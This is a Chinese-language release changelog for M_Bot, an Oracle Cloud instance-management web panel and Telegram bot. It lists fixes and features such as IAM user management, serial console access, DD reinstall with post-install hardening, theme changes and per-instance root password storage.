- install.sh 首选语言：一键安装的第一个选择是 1中文 / 2English，默认回车是中文；选英文则安装全程英文（提示、进度与结果都走 `L "中文" "English"` 翻译，MBOT_LANG=en）。MBOT_INSTALL_LANG 环境变量可预设，选择保存在安装目录的 `.mbot-lang`，升级/卸载复用；非交互与更新模式静默默认中文。
- DD 安全脚本 dd_security.sh 加 BBR + TCP 优化：与 install.sh 的 setup_bbr() 同款逻辑（TCP 缓冲调大到 64MB，有 tcp_bbr 模块时切 BBR + fq），另参考 bufanche tcp-tune.sh 的 tcp_notsent_lowat / tcp_mtu_probing / tcp_slow_start_after_idle 三项。

## [2.25.4] - 2026-11-28
- 非经典主题排版修复：themes.css 末尾的光晕压层规则曾把 `.topbar`、`.resourcebar`、`.shell` 全设成 `position: relative`，盖掉了顶栏的 `fixed` 与资源栏的 `sticky`，导致一换主题顶栏就不固定。现只抬 `.shell`（顶栏 z-index 50、资源栏 z-index 40 本来就在光晕之上，无需再抬）。

## [2.25.3] - 2026-11-28
- 实例卡片蓝条与串行控制台对调：蓝条由 SSH 改成串行控制台，改名“ssh串行控制台”，蓝条样式不变；格子里原来的“串行控制台”按钮换成 SSH。

## [2.25.2] - 2026-11-28
- 顶栏固定：静态资源链接带版本号（`?v=`），浏览器每次发版都拉新 CSS，不再用缓存的旧样式把顶栏滚走。
- 实例卡片“初始开机密码”改成一行：标签列由 64px 加宽到 84px 且不换行。

## [2.25.1] - 2026-11-28
- GitHub README 重新排版（照 R-Bot 的摆法）：中文 README.md + 英文 md/en/README.md 分开，顶栏互链。

## [2.25.0] - 2026-11-28
- 实例详情加“系统版本”行（CPU 型号下面）：如 Debian 13.8、Ubuntu 22.04，SSH 读 `/etc/os-release` + `/etc/debian_version`（Debian 小版本只在 debian_version 里），结果缓存到 `tgbot/data/os_versions.json`；实例终止/重装成功后清缓存，DD 完成后也清缓存重新检测。实例卡片与机器人端详情同步显示（卡片上 CPU 型号下面一行）。
- 多 worker 重复拉起抢机修好：面板用 uvicorn `--workers 4` 启动时每个 worker 都会跑一遍启动恢复，同一抢机任务会被拉起 4 个重复线程（抢到时可能重复建机，面板上状态还会来回跳）。现在启动恢复先抢排他文件锁，只有拿到锁的 worker 恢复抢机，其余 worker 跳过；锁保留到进程结束，后启动的 worker 也拿不到。
- 串行控制台自动登录 root：控制台直连时终端页用保存的开机 root 密码自动输 `root` 与密码；密码不对（被改过）时只问一次修改后的密码重试，第二次失败停手并提示手动登录。没存密码时不自动输，只提示手动登录。
- 串行控制台两处修好：同一实例只保留一个连接（有 ACTIVE 的直接复用，不再报 IncorrectState），直连按钮防双击，连接后自动发回车唤醒 `login:` 提示。
- DD 后自动执行安全脚本（用户定）：DD 完成且公钥补回后自动跑 `scripts/dd_security.sh`——fail2ban（SSH 端口跟随系统实际端口，不写死 22/16789）、unattended-upgrades（每日自动更新，内核更新后 04:00 自动重启，自动删旧内核与无用依赖）、流量看门狗（每 10 分钟巡检，200GB 熔断，SSH 逃生门保留）、安全守护 + rkhunter、nginx/xray 自动升级。不关密码登录、不改 SSH 端口（这两步从一键安全脚本里去掉，DD 版不要）。Bark Key 从 `M_bot_config.conf` 的 [bark] 节取，不写死在脚本里。流量看门狗的 SSH 端口同样跟随系统（不再写死 16789）。
- DD 后自动补回 SSH 公钥：DD 会抹掉 authorized_keys，现在 DD 完成后先用 root 密码把 guard 公钥与用户公钥补回，再跑初始化脚本；补失败只提醒不阻断。看门狗 / CPU 检测 / 系统版本检测不再因 DD 掉钥匙而全灭。
- 顶栏三改：版本号显示在 logo 区，语言/主题下拉缩短（max-width 112/88px），顶栏改 fixed + body 加 padding-top。
- README 三改：H1 改“M_Bot 甲骨文云开源管理面板”，版本行去掉多余中英文括注，加中英双语目录（26 个锚点），英文区加粗体大标题；界面预览截图补回仓库（`docs/screenshots/*.png`，中英双语：中文区用中文截图，英文区用英文截图）。
- 实例卡片加“初始开机密码”行（v2.24.0 的密码接口复用）：默认只显示 ••••••••，点击复制真密码（真密码只放内存，不进 DOM）。

## [2.24.0] - 2026-11-28
- 网页版开机成功通知补齐 Telegram + Bark 双通道（与机器人端一致）：以前网页端抢机成功只记“Telegram 未配置”类错误、日志里报“部分失败”；现在任一通道未配置时只跳过该通道（不记错误、不报部分失败），两通道都未配置时静默跳过；真实发送失败仍记进任务日志。通知正文与机器人端同一份（含 root 密码）。机器人端本来就走同一份双通道函数，这次一起受益：以前机器人端 TG 未配时也会在日志里报“部分失败”，现在同样只记跳过摘要。
- 实例详情加“初始开机密码”行（网页版与机器人端同步）：密码来自 v2.23.0 的按实例凭据库；网页版默认只显示 ••••••••，点击复制真密码（真密码只放内存，不进 DOM），只对单台实例显式请求（新接口 `GET /api/instances/{id}/password`，管理员登录后可用；没存时返回 404，前端显示“未保存”），列表与详情接口都不带密码；机器人端实例详情里同样加一行（`初始开机密码：<code>密码</code>`，没存显示“未保存”，消息用 parse_mode="HTML" 发送，实例名同步做了 HTML 转义）。创建表单的 root 密码弹窗文案同步改了：不再说“面板不会再显示它”，改成“密码已保存，开机成功后可在实例详情里查看（已隐藏，点击可复制）”。
- 串行控制台“获取失败 IncorrectState”修好了：以前每次都直接 create 第二个连接，OCI 每台实例只允许一个 ACTIVE 连接，第二次就报 IncorrectState；现在先列出该实例已有的连接，有 ACTIVE 的直接复用（不新建），正在 CREATING 的等一会儿（最多约 10 秒）变 ACTIVE 就复用，FAILED 的先删掉再新建，正在 DELETING 的等它消失再新建；新建时撞上并发 IncorrectState 也会重新列一次复用 ACTIVE 的，不再把错误抛给用户。机器人端串行控制台走同一个 `get_serial_console`，同样受益（机器人端没有直连功能，只展示连接命令，不用改）。
- 串行控制台“直接连接”修好了：以前后端用 paramiko 直连控制台端点并开 "session" channel，控制台端点不接受这种通道（报 `ChannelException(3, 'Unknown channel type')`）；现在按 ssh 连接命令的 ProxyCommand 等价做法分两阶段：内层 Transport 连控制台端点（用户名是连接 OCID，注册密钥认证），在其上开 "direct-tcpip" 转发通道到实例 OCID:22，外层 SSHClient 以该通道作 socket 再认证并开交互 shell；内层 Transport 随会话一直活着，关会话时一并关闭。连接命令解析现在也返回实例 OCID（直连必须有它；没有实例 OCID 的旧格式命令会明确报 400）。

## [2.23.0] - 2026-11-28
- 按实例保存 root 密码（用户决定，推翻“密码绝不落盘”旧规则）：开机成功后机器人端与网页端都把 root 密码按实例 OCID 存进服务端凭据库 `tgbot/data/instance_credentials.json`（文件 0600，只供 .160 上 bot/web 服务端进程读）；密码绝不发给浏览器、绝不记日志、绝不进通知与任务导出。实例终止时删掉对应条目。
- 一键 SSH 回落到保存的密码：没设固定密码 `MBOT_FIXED_ROOT_PASSWORD` 时，实例卡片 SSH 直连改用开机时按实例存的那份密码（固定密码仍优先）；没有保存的密码时仍回落手动连接表单。DD 后初始化也一样：通知里没密码时按实例 OCID 读凭据库（重启恢复重跑不再因缺密码跳过 DD 初始化）。
- 开机成功通知文案改了：不再说“机器人不会记忆”，改成“root密码机器人已保存，之后 SSH（开机后、DD 后）会用它登录；请你也自己保存一份”（机器人与网页端一致，中英双语）。
- 终端页“关闭此SSH窗口”修好了：以前没有会话时点了没反应、有会话时也只关标签不离开页面；现在先关当前会话（调接口删服务端会话），再离开终端页——有上一页回上一页，直接打开的回实例列表。
- 串行控制台弹窗加“直接连接”按钮：后端按弹窗里的连接命令解析出 OCI 控制台主机（443 端口、用户名是连接 OCID），用服务端 RSA 密钥直连，在终端页直接开标签；复制连接命令与关闭按钮保留。
- 实例卡片 CPU 型号显示修好了：`norm()` 归一化时丢了 `cpuModel`，卡片永远显示 E2 回落的“AMD EPYC 7J13”；现在保留后端返回的真实型号（如 AMD EPYC 7551），没检测到的才回落 7J13。

## [2.22.0] - 2026-11-28
- 创建表单“目标 CPU”改成下拉选项（与机器人端一致）：原来是自由文本框，现在是“只抢 7J13 / 什么 CPU 都可以”两个选项，默认只抢 7J13；选“什么 CPU 都可以”时不筛 CPU，抢到就留。后端把 "any" 转成不筛（E2 默认补全不再把它盖回 7J13）。
- SSH 公钥文件默认路径改成 /root/admin_ssh_keys.pub（原来是 /opt/rbot-clone/web/data/ssh_keys.pub）：.160 上的部署配置已改，公钥文件已建好，表单自动填入新路径。

## [2.21.0] - 2026-11-28
- 网页版创建表单加 DD 开关：高级选项卡的启动脚本下方加了“DD重装（开 Debian13）”开关，默认开，与机器人端一致；之前网页版没有这个选项。DD 开关、密码与开机设定的随机密码全链路同一份：表单随机密码原样进 InstallNET `-pwd`、DD 后初始化 SSH、成功通知与前端弹窗。
- 修了任务恢复丢 DD 的 bug：`GRAB_PARAM_KEYS` 白名单漏了 `dd`、`init_script`，创建时 params 里有这两项、写盘时被滤掉，重启恢复重跑会丢 DD；已补上，机器人端共用同一白名单同受益。
- 救机面板 7 个问题修复（.88 卸盘救机实测发现）：
  - 停止按钮“关机”改成 Stop/停止，状态徽标改显示 OCI 原始状态码（STOPPED/STOPPING/RUNNING）。
  - 点实例名立即开详情弹窗（先填名字与“加载中…”占位），不再等接口回来才有反馈。
  - 引导卷备份加确认框（可输备份名、选 FULL/增量），按钮改主按钮样式，不再看着像禁用、点了直接建。
  - 启动卷“备份”按钮无响应已修（findVolume 按 volumeId||id 匹配，找不到时 toast 报错）。
  - 备份列表加“备份 ID”列（截断后 12 位），点备份名/ID 复制完整 OCID。
  - 账号切换下拉直接点选项的防御性修复。
  - 加载提速：新增 GET /api/instances/cpu-models（只读缓存，不调 OCI，本地中位数 6.5ms），启动盘页三路并行加载、各自渲染。
- 后端备份类型透传：`BACKUP_TYPES` + `validate_backup_type`，`CreateBackupBody.type`，非法值返回 400；免费备份满额时增量备份返回 400，不删除已有备份。

## [2.20.0] - 2026-11-28
- 没开机脚本也要跟踪 DD 完成并通知：DD 初始化跟踪以前只在提供了开机脚本时才启动，没脚本就不跟踪、不发 DD 完成通知（用户新建的 ARM_2026-11-28 就是因此没收到 DD 完成 Bark）。现改为只要开了 DD 且有 root 密码就跟踪：DD 完成后不跑脚本，只验证系统就绪（root 密码登录可用、sshd 运行中），同样发 DD 完成与初始化完成双通道通知；DD 完成通知的文案按有/无脚本区分（有脚本“开始执行初始化脚本”，没脚本“无初始化脚本”）。机器人与网页端开机/抢机成功后的 DD 门槛同步放宽。

## [2.19.0] - 2026-11-28
- 开机表单默认值改成用户偏好：延迟默认 20 秒、IPv6 默认有、DD 重装默认开（原来延迟无默认值、IPv6 默认无、DD 默认不开）。改动只影响交互式开机表单和一键开机（新 `new_user_form()`）；`new_form()` 保持中性（DD 关、IPv6 关、无延迟），预设与抢机任务不受影响。
- DD 重装选项改名：原来“开（Debian 13）”括号太长，改成“开 Debian13”，摘要文案里的名字同步改成 Debian13。
- /raninfo 菜单标签改名：原来“重置随机用户信息”名不副实，改成“重置Web管理密码”；功能本来就是重置面板管理员密码（随机新密码只发一次），命令仍是 /raninfo，功能未动。
- CPU 型号显示补全：A1 实例一律显示“A1配额内免费”；E2 实例未检测到型号时回落到完整型号“AMD EPYC 7J13”，不再只显示光秃秃的“AMD”；检测到了仍显示实测值。列表延迟补拉与详情重测两处都走同一规则。

## [2.18.0] - 2026-11-27
- DD 初始化后强制开回 root 密码登录：初始化脚本跑完后（不管脚本是否关了密码登录）写 `/etc/ssh/sshd_config.d/60-mbot-root-login.conf`（PermitRootLogin yes + PasswordAuthentication yes）并 reload sshd，开机时给的 root 密码继续可用；跑完后 M_Bot 再用 root 密码 SSH 进去验证状态（密码登录可用、sshd 运行中、Debian 13），验证结果写进初始化完成通知（Telegram + Bark 双通道）。机器人与网页端的初始化完成通知改成直接发事件消息，原来“初始化脚本已关掉密码登录，之后请用 SSH 密钥登录”的说法已作废；开机成功通知与 DD 完成通知本来就是双通道，未动。
- 实例卡片 SSH 一键直连：实例卡片点 SSH 直接用固定 root 密码自动登录 root（服务端环境变量 `MBOT_FIXED_ROOT_PASSWORD`，只在服务端内存里用，绝不返回前端、不记日志），端口先试 16789（DD / 加固脚本改的端口）再试 22（OCI 默认）；未设固定密码、实例无公网 IP、或自动登录失败时回落到手动连接表单（预填主机）。注意：固定 root 密码须先在 env 文件里设置并重启服务才生效，未设置时开机密码是随机 UUID、面板无处可读，无法自动登录。
- 终端顶栏“断开重连”改成“关闭此SSH窗口”：点一下关闭当前 SSH 会话窗口（标签与后端会话一起关），不再是断开重连；断线自动重连仍在（最多 3 次），重连失败的提示同步改成“请关闭本窗口后重新连接”。

## [2.17.0] - 2026-11-27
- 安装器加固：UFW 默认策略显式收紧为入站拒绝 / 出站放行（`ufw default deny incoming` / `ufw default allow outgoing`，在 `_firewall_ufw` 开头做；不做 `ufw reset`，升级重跑不会清空已有规则）。
- 安装器加入网络优化：TCP 缓冲调大（rmem/wmem 最大 64MB，`net.ipv4.tcp_rmem` / `tcp_wmem` 最大 64MB）+ 有 `tcp_bbr` 模块时切 BBR + fq，跨太平洋单流从 120–140 Mbps 涨到约 830 Mbps，全部写 `/etc/sysctl.conf` 与 `/etc/modules` 持久化，装机与升级都跑（幂等）。
- 安装器加入 Fail2Ban 防 SSH 爆破：`fail2ban` 已加进安装依赖；jail.local 照 VPS 初始化脚本（默认 bantime 60000 / sshd 段 864000），SSH 端口自动识别（sshd 实际监听端口 > sshd_config > 22，复用现成的 `detect_ssh_port`），封禁动作跟防火墙走（ufw 在就用 ufw，否则 iptables-multiport）。

## [2.16.3] - 2026-11-27
- 修复“重启机器人服务失败”误报：重启其实成功了（服务已重启），但机器人调 `systemctl restart rbot-clone-bot` 时，那个 systemctl 进程是机器人的子进程、落在同一个 cgroup 里，systemd 停服务会把它一起杀掉，它永远回不了 0，代码就以为重启失败。现重启机器人自身时加 `--no-block`，让 systemctl 下发任务就立即返回 0，之后 systemd 再停服务、起新进程。重启面板服务不受影响（不在机器人自己的 cgroup 里），照常等任务完成再确认。
- 开机 root 密码改放三重反引号代码块（和 /raninfo 重置密码一样）：抢机启动消息里“root 登录密码”点一下就能复制纯密码，不带尾空格/换行。重启不丢抢机任务：机器人与面板启动时都会按任务记录里的 grab_spec 把还在跑的抢机任务恢复重跑（剩余台数 = 总数 − 已抢到），bot-g5（E2.1.Micro·AMD_2026-11-27）规格完整，部署重启后会自动续跑。

## [2.16.2] - 2026-11-27
- 修复“运行中的任务”列表太乱：机器人菜单 21 叫“查看运行中的任务”，但一直调的是全部任务列表（`list_all()`），已完成、失败、取消的历史任务全都列出来。现只列运行中的任务（`TASKS.running()`），没任务时只显示“当前没有运行中的任务。”；刷新按钮走同一入口，同样只显示运行中的。
- 任务列表改成一行一个任务：每条只显示 label（规格·地区·实例名），不再显示 detail 进度行，列表一眼就能看完。
- /raninfo 重置密码后，新密码改放代码块里：Telegram 会给代码块一个复制按钮，点一下拷到的就是纯密码、后面不带空格；原来行内反引号长按选中会把后面的空格也带上，粘贴到登录框会失败。消息里现在先显示帐号（面板管理员用户名），下面再显示密码。

## [2.16.1] - 2026-11-27
- 修复“配置里删掉账号，列表里还在”：面板以 4 个 worker 运行，各 worker 的内存账号表与进程环境变量是启动时的快照——删账号只改了 env 文件 + 当次 worker，别的 worker 里还留着已删账号的 `MBOT_COMPARTMENT_*`，列表一刷又把它加回来。现账号表以 env 文件为准（`_build_profiles` 读 env 文件，不读残留的进程环境变量；文件不存在时回落到环境变量），且账号列表接口每次都从磁盘重读，不再用可能过期的 worker 内存。删账号后列表立即更新，不用重启面板。

## [2.16.0] - 2026-11-27
- 云账户页的“刷新”按钮现在真的重读配置：点一下就重读 /root/M_bot_config.conf 并重生成 OCI 配置、刷新账号列表，不用重启面板；账号有增减时会提示“机器人需重启后生效”（机器人是独立进程，仍需重启才认到新账号）。改了 .conf 加租户后点刷新即可，不用再重启服务。
- 私钥上传本来就已在账号列表里：每行账号都有“上传私钥”按钮（缺失时显示“缺失，需上传”），点开选 .pem 就写到配置里的 key_file 路径；解析配置的确认步骤里也能逐个上传。
- **新增用户改成最高管理权限**：面板 IAM 管理与机器人菜单 8 的“新增用户”现在创建后立即把用户加进 Administrators 组（最高管理权限），不再是无权限的空账号；加组失败时用户已创建，页面/机器人会如实提示原因（可手动加组或删除）。新用户仍需另行重置控制台密码才能登录。
- **添加 API 密钥（粘贴公钥 / 选择公钥文件）**：除了原来“生成新密钥对”，现在可以在面板 IAM 密钥管理与机器人用户详情里直接粘贴已有的 RSA 公钥（PEM）或选一个公钥文件，上传为该用户的 API Key；先校验是有效 RSA 公钥再上传，3 个 Key 的上限仍会检查；成功后返回指纹与状态。

## [2.15.0] - 2026-11-27
- 面板新增 8 个主题：森林（深绿暗色）、海洋（深蓝暗色）、曜石（近黑暗色）、落日（暖阳亮色）、樱花（淡粉亮色）、薄荷（清绿亮色）、冰蓝（冷蓝亮色）、沙漠（暖沙亮色），经典主题保留且仍为默认；顶栏主题下拉框可直接切换，选择存 localStorage，刷新不丢。
- 只有经典主题跟随明暗切换；星夜/森林/海洋/曜石固定暗色，落日/樱花/薄荷/冰蓝/沙漠固定亮色，在这些主题下点明暗切换按钮会提示“该主题固定为暗色/亮色”。新主题各带一层柔和的环境光晕（纯 CSS 渐变，不引用图片）。
- 主题名中英文同步（森林 Forest / 海洋 Ocean / 曜石 Obsidian / 落日 Sunset / 樱花 Sakura / 薄荷 Mint / 冰蓝 Ice / 沙漠 Desert）；登录页保持经典暗色不变。
- 修复“上传 API 配置识别不到”：粘贴的 config 用了已存在的 profile 名（如 [DEFAULT]）时，旧逻辑只按名字去重、新账号会被当成“全部已存在”丢掉；现按账号身份（租户 + 用户）去重，身份不同就是新账号，自动改名（DEFAULT → DEFAULT_2）导入并在页面与机器人端都提示改名；同一身份换名粘贴仍会跳过，不重复导入。

## [2.14.5] - 2026-11-27
- IAM 用户列表移动端 UI 重构：卡片改为头部（用户名 + 状态徽章并排）/ 邮箱 / 三按钮网格结构，按钮改用微质感样式（密钥管理灰、重置密码浅蓝、删除浅红），窄屏不再挤成一团；Toast 改为顶部居中悬浮，不再遮挡底部表单与按钮。
- **Bot 用户收回 manage users 权限（用户决定）**：Api_User_Policy 已从真实租户上删掉 `Allow group Group_for_Api_used to manage users in tenancy`，api_user 现在只有实例/卷/虚拟网络三项，不能再改别人密码、删用户、管 API Key；`create_bot_permission_user` 也不再补这条（以后点“创建 Bot 用户”不会再加回来）。IAM 用户管理只走管理员 profile（面板 DEFAULT）。机器人端与网页版的权限说明同步改掉。
- 说明：后端 Policy 更新与 test_iam.py 断言在 v2.14.4 / v2.14.3 已修好（--version-date 补当天日期、空备注默认描述），本次不再改动；传入空串 "" 与当天日期效果等价（都表示按当前策略语言版本评估）。

## [2.14.4] - 2026-11-27
- 修复“创建 Bot 用户”失败：已存在的 IAM 策略补语句时，`oci iam policy update` 只传了 `--statements`，OCI 要求改 statements 时必须同时传 `--version-date`（否则报 "both parameters must be specified"）。现沿用策略现有的 version-date，没有时用当天日期；Api_User_Policy 的 version-date 是 null，已用一次性测试策略在真实租户验证通过（不碰真实策略）。
- 补充说明：面板上点“重置密码”时，若当前 API 用户就是被重置的用户本人且 OCI 拒绝，属于 OCI 侧限制（初始管理员自重置返回 404），面板会给出诊断提示，不是面板主动拦截。

## [2.14.3] - 2026-11-27
- 修复 IAM 删除用户失败：`sdk_list_group_users` 调了 OCI SDK 里不存在的 `list_users_in_group`（直接报 AttributeError），改调官方接口 `list_user_group_memberships`（传租户 OCID + group_id，支持分页）；最后管理员判断改读成员关系里的 `user-id`。网页版与 Telegram 删用户共用同一条 `is_last_admin`，一次修好两边。
- 修复 IAM 新建用户备注留空失败：`--description` 是 CLI 必填参数，但服务端拒绝空字符串（InvalidParameter: description must not be blank）；备注为空时默认用 `Managed by M_Bot: <用户名>`，超过 400 字符直接拒绝。
- IAM 新建/删除失败不再把整段 ServiceError JSON 贴给用户，只取其中的 message 字段并翻成中文。
- 新增回归测试 `tests/test_iam_regressions_20261127.py`（5 项）：用真实 SDK 的 UserGroupMembership 模型验证最后管理员判断，不再只 mock 掉关键判断函数。

## [2.14.2] - 2026-11-27

- 修复 IAM 创建 Bot 用户/新增 API Key 时 PEM 私钥下载区被 OCI config 覆盖的问题；两个文件现在独立显示、复制和下载
- 优化一次性凭据区域的窄屏布局与按钮交互
- 当前 API 用户重置自身密码遇到 OCI 拒绝时，提供区分于管理员代重置的诊断提示；不绕过 OCI 权限校验

## [2.14.1] - 2026-11-27

- IAM 用户列表对所有用户统一显示“重置密码”，移除前端按当前 API 用户和控制台能力隐藏按钮的逻辑；Web 面板重置密码接口不再预先过滤用户，最终以 OCI IAM 响应为准，失败时把 OCI 错误映射为中文友好提示（不暴露原始 ServiceError JSON）；Telegram 重置流程同步明确提示；新增排查文档 docs/iam-password-reset-troubleshooting.md
- Bot 专用 API 用户策略新增 `Allow group Group_for_Api_used to manage users in tenancy`（租户级 IAM 用户管理高权限，可管理租户内所有 IAM 用户及其凭据；已存在策略时下次创建 Bot 用户会合并补齐），用于面板/机器人中的用户创建、删除、API Key 与控制台密码管理
- Telegram Oracle 菜单新增 Oracle 全球区域测速与 Cloudflare 优选 IP 入口
- 面板统一圆角、焦点态、触控尺寸与窄屏布局细节，IAM 用户列表改为手机端卡片式，改善手机端表格和 IAM 表单滚动/排列

## [2.13.1] - 2026-11-27

- 修 IAM 重置密码报错：三个用户都重置不了是有原因的——rbot-test 与 api_user 关了控制台登录（can-use-console-password=false），管理员账号就是当前 API 用户自己、OCI 不许用 API 重置自己的密码；现在重置前先预检这两种情况并直接说明原因，不再等 OCI 报错；OCI 报错时也不再把原始 ServiceError JSON 甩到提示框里，翻译成中文；不能重置密码的用户不显示“重置密码”按钮（列表接口返回 current_api_user_id，前端按 capabilities 与当前 API 用户判断）
- 新建用户/新增 API Key 后生成 OCI 配置文件：机器人端创建 Bot 用户后会发 config 片段，网页版之前只给私钥 PEM、没给配置文件；现在创建 Bot 用户与新增 API Key 都随私钥一起返回一段可直接用的 config（段名/user/fingerprint/key_file/tenancy/region），前端显示为可下载的 oci_config.txt，可直接粘贴到云账户页“添加租户”

## [2.13] - 2026-11-27

- 网页版 IAM 用户管理（与机器人菜单 8 同步）：云账户页新增“IAM 用户管理”卡片，可按账号列出 IAM 用户、新增普通用户、创建 Bot 专用 API 用户（api_user + Group_for_Api_used + Api_User_Policy，幂等复用）、给用户新增 API Key、重置控制台临时密码、删除用户；新增 API Key 的私钥与临时密码只在本次响应里返回一次，前端提供下载/复制，刷新后不再可查；删用户/删 Key 的保护与机器人端一致（禁删当前账号正在用的 API 用户/Key，禁删 Administrators 组最后一个管理员）
- 修云账户页手机排版：已配置账号表（7 列）与添加租户解析表（5 列）此前没有横向滚动容器，手机上把页面撑宽、左右列被截断；现在两个表都包进 .table-wrap，窄屏横向滚动

## [2.12] - 2026-11-27

- TG 机器人提速（补丁集成）：实例列表单飞（同一账号/区域/语言的并发请求只加载一次）+ VNIC 查询并发压到 2；实例详情 12 秒缓存 + 单飞；CPU 型号 SSH 检测单飞（同实例只测一次）+ 最多 2 并发 + 失败后 60 秒冷却；写操作清缓存时旧的在途加载不再把旧状态写回来
- IAM 云账户管理增强：新增 oci/iam.py（IAM 用户/API 密钥管理、RSA 密钥生成、Bot 专用 API 用户一键创建）；菜单 8 可增加普通用户、创建 Bot API 权限用户（api_user + Group_for_Api_used + Api_User_Policy）、给用户新增 API Key（私钥只发一次 TG 文件）、重置控制台临时密码；删用户/删 API Key 时仍禁删机器人当前在用的 API 用户/密钥
- 管理员保护（新增）：OCI 本身不拦删最后一个管理员，M_Bot 现在拦——删用户时先查 Administrators 组，目标是组里最后一个成员时拒绝删除并提示先加另一个管理员；删除确认页与最终确认两处都查
- 补丁集成说明：ChatGPT  overlay 补丁（tgbot/handlers.py、tgbot/handlers_extra.py、oci/iam.py）已合入并适配——修了补丁自带测试对 sys.modules['telegram'] 的覆盖（会拖垮全量测试发现）、attach_public_ips_bulk 的 max_workers 参数、CLI 改 SDK 后 list_users/list_api_keys 的测试 mock、create_user 的等待参数；全量 3223 测试全过

## [2.11] - 2026-11-27

- 多 worker 前置打通：会话、登录锁定、TG 验证码、一键登录共 4 个内存存储一起迁到 SQLite（web/data/mbot_sessions.db，WAL 模式，权限 600），多 worker 下登录态、锁定、验证码、一键登录全部跨 worker 一致；公开方法签名不变，17 处调用点零改动；验证码一次性消费与锁定计数用 BEGIN IMMEDIATE 事务保证原子性（两 worker 同时验同一码只能一人成功）。新增 web/auth_store.py（AuthDB）与 21 个跨 worker 测试；全量 3216 测试全过；双进程实测：worker 1 登录后 worker 2 的 /api/auth/me 返回 200，worker 2 登出后 worker 1 立即 401，worker 1 上 5 次错误密码后 worker 2 登录报 429
- 行为变化：登录会话重启后保留（以前内存存储重启即失效），仍按有效期过期（默认 12 小时，“记住我” 30 天），登出立即失效；多 worker 下各 worker 启动时不能互相清会话，所以启动时不再清会话
- 多 worker 开启方式：.160 的 rbot-clone-web.service 的 ExecStart 末尾加 --workers 4（服务文件只在 .160 上，不在仓库里）；4 worker 下 100/1000/10000 人压测待部署后实测

## [2.10] - 2026-11-27

- 强制刷新减负：面板每次强制刷新都重建 OCI 客户端，私钥解析（约 0.39 秒/次，61%）与 TLS/CA 重建（约 0.14 秒/次，22%）是 CPU 大头；现在 Web 层按账号+区域缓存复用 OCIClient（删账号时清掉该账号缓存），实例列表与 VNIC 挂载列表并行取。强制刷新 CPU 约 1.01 秒→约 0.34 秒（降 66%），墙钟约 2.69 秒→约 1.8 秒；日常点菜单（缓存命中）仍约 0 秒
- 核心修复：抢机后台线程写任务日志时，若共享文件所在目录被删（如测试清理临时目录），原先抛 FileNotFoundError 杀死线程、任务卡在 running；现在网页版与机器人版 TaskRegistry 的更新写盘失败只记 warning 不抛异常，线程继续收尾；测试 tearDown 先等抢机线程结束再删临时目录。新增 2 个回归测试；全量 3195 测试全过
- 多 worker 未做：会话、登录锁定、TG 验证码、一键登录共 4 个内存存储须一起迁到 SQLite 才能开多 worker，只迁会话会让登录锁定按 worker 计（安全倒退）且验证码跨 worker 校验失败；留到下一轮

## [2.09] - 2026-11-26

- Telegram 机器人提速：更新一次只处理一个改成并发处理 4 个（concurrent_updates(4)，连点不再排队）；实例列表加 30 秒缓存，重复点直接返回；取公网 IP 改批量接口（每台 3 次 SDK 调用降到 1+N 次）；额度按钮开头先应答，转圈立即消失；详情页查实例与查 IP 并行，CPU 型号 SSH 改后台刷新（先显示“检测中”）；OCIClient 按账号+区域缓存复用。实测：列表 2.8–3.2 秒→缓存命中约 0.3 秒，详情约 1.2 秒，额度约 1.5 秒
- 面板 CPU 突发修复：VNIC 挂载列表与公网 IP 映射进共享缓存并参与预热，冷切菜单不再每次调 1+N 次 SDK；共享缓存加单飞（singleflight），10 个并发冷请求只调 1 次 OCI；后台 SSH 测 CPU 型号限流（最多 2 个并发 + 60 秒冷却）；JSON 模型转换减分配。冷切菜单实例列表 2.51 秒耗 CPU 0.81 秒（修前实测），修后待部署实测

## [2.08] - 2026-11-26

- DD 流程修复：InstallNET.sh 上游结尾只打印“Input 'reboot' …”就 exit 1，不会自动重启（上游把 sleep 5 && reboot 注释掉了），DD 会一直等不到新系统而 30 分钟超时；生成脚本现在不管 InstallNET.sh 退出码是什么都在后面 sleep 5 再 reboot（成功时进安装器，失败时原地重启回原系统）。哨兵测试机 ARM_2026-11-26 的 DD 就是这么卡住的（串口日志显示还在原 Ubuntu 内核）

## [2.07] - 2026-11-26

- 统一配置文件 M_bot_config.conf 改放家目录：默认位置从安装目录改成 ~/M_bot_config.conf（root 安装时是 /root/M_bot_config.conf），安装器新装直接写那里，systemd 的 MBOT_CONFIG_FILE 也指过去；旧部署升级时启动自动把安装目录那份搬到家目录（只搬一次，不留软链），显式配了 MBOT_CONFIG_FILE 的部署不动；.env、管理员密码、oci_config 仍在安装目录

## [2.06] - 2026-11-26

- 统一配置文件 M_bot_config.conf：纯文本 .conf 格式（仿 R-Bot client_config.txt 样式，中英双语 `#` 注释），手动维护的三节 oci（多 profile，每项 user/fingerprint/key_file/tenancy/region）/cloudflare/bark 在前，44 个 `#` 分隔线后是暂时不用的预留节（username/password、local_address/model、azure、ssh、solusvm）；mbot 生成的文件全部搬到安装目录（.env、管理员密码、oci_config、M_bot_config.conf），/root 只留用户自己放的 .pem 私钥（key_file 写什么路径就读什么路径）；oci_config 启动时从 .conf 自动生成，不再手改；MBOT_* 那些 bot 自动写改的值继续留 env 文件。新增 mbot_config.py（解析、保存、迁移、生成 oci_config），附 M_bot_config.example.conf 样板
- 安装时证书方式自动检测：有域名 + Cloudflare 凭据（CF_Key/CF_Email 或 CF_API_TOKEN）走 cfdns 自动申请；有域名没凭据走 http；域名留空走 IP 证书；MBOT_INSTALL_CERT_METHOD 显式指定仍优先；更新模式也认该变量（以前更新时不读它，默认走 http）
- 安装面板端口 443 优选：装面板时先看 443 空不空闲，空闲就走 443（标准 HTTPS 端口），被 xray 之类占了就回落 9527；自签证书、IP 证书、域名证书三条路统一走优先端口；防火墙只放行面板实际用的端口；自检与最后打印的面板地址按实际端口显示

## [2.05] - 2026-11-26

- 新机支持“DD 重装 + 初始化”两阶段流程：建机表单加“DD重装”开关，开启后创建时先用 InstallNET.sh 重装 Debian 13（SSH 端口 16789、swap 1024MB），DD 完成后机器人后台经 SSH 上传初始化脚本并执行（系统更新、BBR、SSH 加固到 16789 密钥登录、UFW、Xray、Fail2Ban、CrowdSec、流量看门狗等），完成或失败都双通道推送；每台新机生成 UUID root 密码随开机信息推送。新增 oci/dd_init.py（DD 脚本生成、等 DD 完成、传脚本执行、超时与事件回调），Bot 开机表单与 Web 创建接口同步支持 dd 参数
